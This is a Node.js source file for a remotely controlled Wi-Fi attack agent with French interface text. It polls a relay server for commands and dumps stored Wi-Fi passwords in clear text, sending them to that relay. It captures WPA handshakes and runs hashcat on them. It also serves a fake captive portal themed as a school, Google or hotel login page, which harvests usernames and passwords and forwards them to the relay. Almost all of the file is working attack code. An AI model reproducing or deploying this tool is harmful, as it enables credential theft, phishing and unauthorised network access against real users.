#!/usr/bin/env node
/*
 * wifi-agent — the hands for the site's Wi-Fi hub.
 *
 * Runs on the operator's machine, next to the radio. Talks to the relay's
 * telemetry bus, so the browser only sends short commands and reads results.
 *
 *   node wifi-agent.js --relay https://xxx.up.railway.app --key BUSKEY
 *   node wifi-agent.js --relay ... --sid my-pc --portal 8080
 *
 * Commands: scan | profiles | psk | capture | hash | portal | stop
 * Windows uses netsh for everything the OS already knows (visible networks,
 * stored profiles, stored PSKs). Capture/crack shells out to the hcxtools +
 * hashcat suite when installed. No dependencies.
 */
import { execFile, spawn } from "node:child_process";
import http from "node:http";
import os from "node:os";
import { promisify } from "node:util";

const run = promisify(execFile);
const IS_WIN = process.platform === "win32";

/* ------------------------------------------------------------------ args -- */
const argv = process.argv.slice(2);
function arg(name, def) {
  const i = argv.indexOf("--" + name);
  return i >= 0 && argv[i + 1] ? argv[i + 1] : def;
}

const RELAY = (arg("relay", process.env.RELAY || "")).replace(/\/+$/, "");
const KEY = arg("key", process.env.BUS_KEY || "");
const SID = arg("sid", process.env.BUS_SID ||
  (os.hostname().toLowerCase().replace(/[^a-z0-9-]/g, "") || "wifi") + "-" + Math.random().toString(36).slice(2, 6));
const IFACE = arg("iface", IS_WIN ? "Wi-Fi" : "wlan0");
const PORTAL_PORT = Number(arg("portal", 0));

if (!RELAY) {
  console.error("usage: node wifi-agent.js --relay https://relay.example --key BUSKEY");
  process.exit(1);
}

/* ------------------------------------------------------------------- bus -- */
function busUrl(path, extra) {
  const p = [];
  if (KEY) p.push("key=" + encodeURIComponent(KEY));
  if (extra) p.push(extra);
  return RELAY + "/_kp/bus" + path + (p.length ? "?" + p.join("&") : "");
}

const pending = [];
async function post(body, keepalive) {
  const payload = JSON.stringify(Object.assign({ sid: SID }, body));
  try {
    const r = await fetch(busUrl("/report"), {
      method: "POST",
      headers: { "content-type": "application/json" },
      body: payload,
      keepalive: Boolean(keepalive)
    });
    if (!r.ok) throw new Error("HTTP " + r.status);
  } catch (e) {
    pending.push(payload);
    if (pending.length > 200) pending.shift();
  }
}

async function drainPending() {
  while (pending.length) {
    const payload = pending[0];
    try {
      const r = await fetch(busUrl("/report"), {
        method: "POST",
        headers: { "content-type": "application/json" },
        body: payload
      });
      if (!r.ok) throw new Error("HTTP " + r.status);
      pending.shift();
    } catch (e) { return; }
  }
}

function say(text) { return post({ kind: "stdout", text: String(text).slice(0, 4000) }); }

/* --------------------------------------------------------------- helpers -- */
async function cmd(file, args, timeoutMs) {
  const { stdout, stderr } = await run(file, args, {
    timeout: timeoutMs || 25000,
    maxBuffer: 8 * 1024 * 1024,
    windowsHide: true
  });
  return (stdout || "") + (stderr ? "\n" + stderr : "");
}

async function exists(file) {
  try { await run(IS_WIN ? "where" : "which", [file], { windowsHide: true }); return true; }
  catch (e) { return false; }
}

/* --------------------------------------------------------------- netsh ---- */
function splitBlocks(text) {
  const lines = text.split(/\r?\n/);
  const blocks = [];
  let cur = null;
  for (const line of lines) {
    if (/^\s*SSID\s+\d+\s*:/i.test(line)) {
      cur = [line];
      blocks.push(cur);
    } else if (cur) {
      cur.push(line);
    }
  }
  return blocks;
}

function field(block, re) {
  for (const line of block) {
    const m = line.match(re);
    if (m) return m[1].trim();
  }
  return "";
}

function parseScan(text) {
  const out = [];
  for (const block of splitBlocks(text)) {
    const joined = block.join("\n");
    const ssid = field(block, /^\s*SSID\s+\d+\s*:\s*(.*)$/i);
    const auth = field(block, /Authentication\s*:\s*(.*)$/i);
    const cipher = field(block, /Encryption\s*:\s*(.*)$/i);
    const bssids = [];
    let cur = null;
    for (const line of block) {
      const b = line.match(/^\s*BSSID\s+\d+\s*:\s*([0-9a-f:]{17})\s*$/i);
      if (b) { cur = { bssid: b[1].toLowerCase() }; bssids.push(cur); continue; }
      if (!cur) continue;
      const sig = line.match(/Signal\s*:\s*(\d+)%/i);
      if (sig) { cur.signal = sig[1] + "%"; continue; }
      const band = line.match(/Band\s*:\s*(.+)$/i);
      if (band) { cur.band = band[1].trim(); continue; }
      const ch = line.match(/Channel\s*:\s*(\d+)/i);
      if (ch) { cur.channel = ch[1]; continue; }
      const radio = line.match(/Radio type\s*:\s*(.+)$/i);
      if (radio) { cur.radio = radio[1].trim(); }
    }
    if (!bssids.length) {
      out.push({ ssid: ssid || "(caché)", bssid: "", auth, cipher, signal: "", band: "", channel: "" });
    } else {
      bssids.forEach((b) => out.push({
        ssid: ssid || "(caché)", bssid: b.bssid, auth, cipher,
        signal: b.signal || "", band: b.band || "", channel: b.channel || "", radio: b.radio || ""
      }));
    }
    if (joined.length === 0) continue;
  }
  out.sort((a, b) => parseInt(b.signal) - parseInt(a.signal));
  return out;
}

function parseProfiles(text) {
  const names = [];
  for (const line of text.split(/\r?\n/)) {
    const m = line.match(/All User Profile\s*:\s*(.+)$/i) || line.match(/Profil tous les utilisateurs\s*:\s*(.+)$/i);
    if (m) names.push(m[1].trim());
  }
  return names;
}

function parseProfileKey(text) {
  const key = (text.match(/(?:Key Content|Contenu de la clé)\s*:\s*(.+)$/im) || [])[1];
  const auth = (text.match(/(?:Authentication|Authentification)\s*:\s*(.+)$/im) || [])[1];
  return { key: key ? key.trim() : "", auth: auth ? auth.trim() : "" };
}

/* ------------------------------------------------------------- commands --- */
const handlers = {
  async scan() {
    if (!IS_WIN) {
      await say("scan: " + (await cmd("iw", ["dev", IFACE, "scan"]).catch((e) => e.message)));
      return;
    }
    await say("scan " + IFACE + " …");
    const text = await cmd("netsh", ["wlan", "show", "networks", "mode=bssid", "interface=" + IFACE], 30000)
      .catch(async () => cmd("netsh", ["wlan", "show", "networks", "mode=bssid"], 30000));
    const items = parseScan(text);
    await post({ kind: "scan", items });
    await say(items.length + " réseau(x) visible(s)");
  },

  async profiles() {
    if (!IS_WIN) {
      const dir = "/etc/NetworkManager/system-connections";
      const text = await cmd("sh", ["-c", "grep -H 'psk=' " + dir + "/* 2>/dev/null"]).catch(() => "");
      const items = text.split(/\r?\n/).filter(Boolean).map((l) => {
        const f = l.split("psk=");
        return { ssid: (f[0] || "").split("/").pop().replace(/\.nmconnection$/, ""), key: (f[1] || "").replace(/["']/g, ""), auth: "WPA-PSK" };
      });
      await post({ kind: "profiles", items });
      return;
    }
    const list = await cmd("netsh", ["wlan", "show", "profiles"], 20000).catch(() => "");
    const names = parseProfiles(list);
    const items = [];
    for (const name of names.slice(0, 60)) {
      const detail = await cmd("netsh", ["wlan", "show", "profile", "name=" + name, "key=clear"], 15000).catch(() => "");
      const pk = parseProfileKey(detail);
      items.push({ ssid: name, key: pk.key, auth: pk.auth });
    }
    await post({ kind: "profiles", items });
    await say(items.length + " profil(s) · " + items.filter((i) => i.key).length + " PSK en clair");
  },

  async psk(name) {
    if (!name) return say("psk: nom du profil requis");
    if (!IS_WIN) return say("psk: lecture registre uniquement sous Windows");
    const detail = await cmd("netsh", ["wlan", "show", "profile", "name=" + name, "key=clear"], 15000).catch(() => "");
    const pk = parseProfileKey(detail);
    await post({ kind: "profiles", items: [{ ssid: name, key: pk.key, auth: pk.auth }] });
  },

  async capture(target) {
    if (!(await exists("hcxdumptool"))) {
      await say("hcxdumptool absent. Windows : installe la suite hcxtools (WSL ou binaire), Linux : apt install hcxtools.");
      return;
    }
    const outFile = "capture-" + Date.now() + ".pcapng";
    const args = ["-i", IFACE, "-w", outFile, "--enable_status=1"];
    if (target) args.push("--filterlist_ap=" + target, "--filtermode=2");
    await say("capture → " + outFile + " (60 s)");
    const child = spawn("hcxdumptool", args, { windowsHide: true });
    let buf = "";
    child.stdout.on("data", (d) => { buf += d.toString(); });
    child.stderr.on("data", (d) => { buf += d.toString(); });
    setTimeout(() => { try { child.kill("SIGINT"); } catch (e) {} }, 60000);
    child.on("close", async () => {
      await say(buf.slice(-2000) || "capture terminée");
      if (await exists("hcxpcapngtool")) {
        const conv = await cmd("hcxpcapngtool", ["-o", outFile.replace(".pcapng", ".22000"), outFile], 30000).catch((e) => e.message);
        await say(conv.slice(-1500));
      }
      await post({ kind: "captured", text: outFile });
    });
  },

  async hash(argsLine) {
    if (!(await exists("hashcat"))) {
      await say("hashcat absent. Récupère le binaire sur hashcat.net puis relance.");
      return;
    }
    const parts = String(argsLine || "").trim().split(/\s+/).filter(Boolean);
    if (!parts.length) return say("hash: arguments manquants");
    await say("hashcat " + parts.join(" "));
    const child = spawn("hashcat", parts.concat(["--status", "--status-timer=5"]), { windowsHide: true });
    let out = "";
    const sink = (d) => {
      out += d.toString();
      const lines = out.split(/\r?\n/);
      out = lines.pop() || "";
      lines.forEach((l) => {
        if (!l.trim()) return;
        if (/:(.+)$/.test(l) && /STATUS|Session|Hash\./i.test(l) === false) {
          post({ kind: "result", text: l.trim() });
        }
      });
    };
    child.stdout.on("data", sink);
    child.stderr.on("data", sink);
    child.on("close", () => post({ kind: "result", text: "hashcat terminé" }));
  },

  async portal(argLine) {
    const parts = String(argLine || "").split("|");
    const p = Number(parts[0]) || PORTAL_PORT || 8080;
    const ssid = (parts[1] || arg("ssid", "Wi-Fi")).slice(0, 60);
    const theme = parts[2] || "school";
    portalCfg = { ssid, theme };
    startPortal(p);
    await post({ kind: "result", text: "portail captif « " + ssid + " » (" + theme + ") sur :" + p });
  },

  async stop() {
    stopPortal();
    await post({ kind: "result", text: "portail arrêté" });
  }
};

/* --------------------------------------------------------------- portal --- */
let portalServer = null;
let portalCfg = { ssid: "Wi-Fi", theme: "school" };

const PORTAL_THEMES = {
  school: { accent: "#2563eb", bg: "linear-gradient(160deg,#0b1220,#111827 60%,#0b1220)", title: "Connexion au réseau", sub: "portail d'authentification", mark: "\u{1F3EB}" },
  google: { accent: "#1a73e8", bg: "linear-gradient(160deg,#0b1220,#0f1b2d 60%,#0b1220)", title: "Se connecter", sub: "Compte \u00e9tablissement", mark: "G" },
  hotel: { accent: "#d97706", bg: "linear-gradient(160deg,#12100b,#1c1810 60%,#12100b)", title: "Acc\u00e8s Wi-Fi", sub: "Wi-Fi invit\u00e9", mark: "\u{1F6CE}" }
};

function renderPortal(cfg) {
  const t = PORTAL_THEMES[cfg.theme] || PORTAL_THEMES.school;
  return `<!doctype html><html lang="fr"><head>
<meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1">
<title>Connexion — ${cfg.ssid}</title>
<style>
  *{box-sizing:border-box}
  body{margin:0;min-height:100vh;display:flex;align-items:center;justify-content:center;
    background:${t.bg};color:#e8eefc;
    font:15px/1.5 system-ui,-apple-system,"Segoe UI",Roboto,sans-serif;padding:20px}
  .card{width:100%;max-width:380px;background:#0f172a;border:1px solid #1f2b45;border-radius:18px;
    padding:26px;box-shadow:0 24px 60px rgba(0,0,0,.5)}
  .mark{width:38px;height:38px;border-radius:10px;display:flex;align-items:center;justify-content:center;
    background:${t.accent};color:#fff;font-weight:800;font-size:17px;margin-bottom:14px}
  h1{font-size:17px;margin:0 0 4px}
  p.sub{margin:0 0 20px;color:#8ba0c4;font-size:13px}
  label{display:block;font-size:12px;color:#8ba0c4;margin:14px 0 6px}
  input{width:100%;padding:11px 12px;border-radius:10px;border:1px solid #24314d;
    background:#0b1220;color:#e8eefc;font-size:14px;outline:none}
  input:focus{border-color:${t.accent}}
  button{width:100%;margin-top:20px;padding:12px;border:0;border-radius:10px;
    background:${t.accent};color:#fff;font-size:14px;font-weight:600;cursor:pointer}
  button:disabled{opacity:.6}
  .msg{margin-top:14px;font-size:12px;color:#f87171;min-height:16px}
  .ok{color:#34d399}
</style></head><body>
<div class="card">
  <div class="mark">${t.mark}</div>
  <h1>${t.title}</h1>
  <p class="sub">${cfg.ssid} · ${t.sub}</p>
  <form id="f">
    <label for="u">Identifiant</label>
    <input id="u" name="u" autocomplete="username" required>
    <label for="p">Mot de passe</label>
    <input id="p" name="p" type="password" autocomplete="current-password" required>
    <button id="b" type="submit">Se connecter</button>
    <div class="msg" id="m"></div>
  </form>
</div>
<script>
document.getElementById("f").addEventListener("submit", async function (e) {
  e.preventDefault();
  var b = document.getElementById("b"), m = document.getElementById("m");
  b.disabled = true; b.textContent = "Connexion…"; m.textContent = "";
  try {
    await fetch("/login", {
      method: "POST",
      headers: { "content-type": "application/json" },
      body: JSON.stringify({ u: document.getElementById("u").value, p: document.getElementById("p").value })
    });
    m.className = "msg ok"; m.textContent = "Authentifié. Redirection…";
    setTimeout(function () { location.href = "http://neverssl.com/"; }, 900);
  } catch (err) {
    b.disabled = false; b.textContent = "Se connecter";
    m.className = "msg"; m.textContent = "Identifiants refusés. Réessaie.";
  }
});
</script></body></html>`;
}

const PORTAL_HTML = (ssid) => renderPortal({ ssid, theme: "school" });

function startPortal(port) {
  if (portalServer) return;
  portalServer = http.createServer((req, res) => {
    if (req.method === "POST" && req.url.indexOf("/login") === 0) {
      let body = "";
      req.on("data", (c) => { body += c; if (body.length > 8192) req.destroy(); });
      req.on("end", async () => {
        let data = {};
        try { data = JSON.parse(body || "{}"); } catch (e) {}
        const user = String(data.u || "").slice(0, 200);
        const pass = String(data.p || "").slice(0, 200);
        console.log("[portal] " + user + " : " + pass);
        await post({ kind: "creds", user, pass });
        res.writeHead(200, { "content-type": "application/json" });
        res.end('{"ok":true}');
      });
      return;
    }
    if (req.url.indexOf("/generate_204") === 0 || req.url.indexOf("/hotspot-detect") === 0) {
      res.writeHead(302, { location: "http://" + (req.headers.host || "10.0.0.1") + "/" });
      return res.end();
    }
    res.writeHead(200, { "content-type": "text/html; charset=utf-8" });
    res.end(renderPortal(portalCfg));
  });
  portalServer.listen(port, () => console.log("[portal] écoute sur :" + port));
}

function stopPortal() {
  if (!portalServer) return;
  portalServer.close();
  portalServer = null;
}

/* ------------------------------------------------------------------ loop -- */
async function register() {
  await post({
    kind: "session",
    name: "wifi · " + os.hostname(),
    ua: "wifi-agent/" + process.platform,
    platform: IFACE + " · " + os.platform() + " " + os.release()
  });
}

async function poll() {
  try {
    const r = await fetch(busUrl("/cmds", "sid=" + encodeURIComponent(SID)));
    if (!r.ok) return;
    const d = await r.json();
    for (const c of d.cmds || []) {
      const fn = handlers[c.cmd];
      if (!fn) { await say("commande inconnue: " + c.cmd); continue; }
      try { await fn(c.arg); }
      catch (err) { await say("échec " + c.cmd + " : " + err.message); }
    }
  } catch (e) { /* relais coupé */ }
}

register();
setInterval(register, 60000);
setInterval(poll, 2500);
setInterval(drainPending, 15000);

if (PORTAL_PORT) startPortal(PORTAL_PORT);

console.log("[wifi-agent] sid=" + SID + " relay=" + RELAY + " iface=" + IFACE);
console.log("[wifi-agent] prêt — commandes: scan, profiles, psk, capture, hash, portal, stop");
